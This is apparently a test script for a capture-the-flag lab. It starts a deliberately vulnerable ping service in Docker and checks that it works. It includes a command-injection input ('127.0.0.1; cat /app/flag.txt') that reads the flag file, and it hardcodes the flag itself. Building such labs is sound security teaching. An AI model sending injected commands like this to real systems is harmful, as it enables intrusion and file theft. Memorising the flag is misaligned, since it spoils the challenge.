#!/usr/bin/env bash
set -e
cd "$(dirname "$0")"
PORT=8010
FLAG="OWL{c0mm4nd_1nj3ct10n_pwn3d_3b5f2c}"
BASE="http://127.0.0.1:$PORT"
echo "=== challenge-10-command-me ==="
docker compose up -d --build
for i in $(seq 1 30); do curl -sf $BASE/ >/dev/null && break || sleep 1; done
echo "[+] up"
if curl -sf $BASE/ | grep -q "$FLAG"; then echo "FAIL leaked on homepage"; exit 1; fi
# normal ping should work
if ! curl -sf -X POST -d "host=127.0.0.1" $BASE/check | grep -q "PING"; then echo "FAIL normal ping"; docker compose logs; exit 1; fi
echo "[+] normal ping OK"
# command injection
if ! curl -sf -X POST --data-urlencode "host=127.0.0.1; cat /app/flag.txt" $BASE/check | grep -q "$FLAG"; then echo "FAIL injection"; curl -s -X POST --data-urlencode "host=127.0.0.1; cat /app/flag.txt" $BASE/check | head -n 40; exit 1; fi
echo "[PASS] flag via injection"
docker compose down
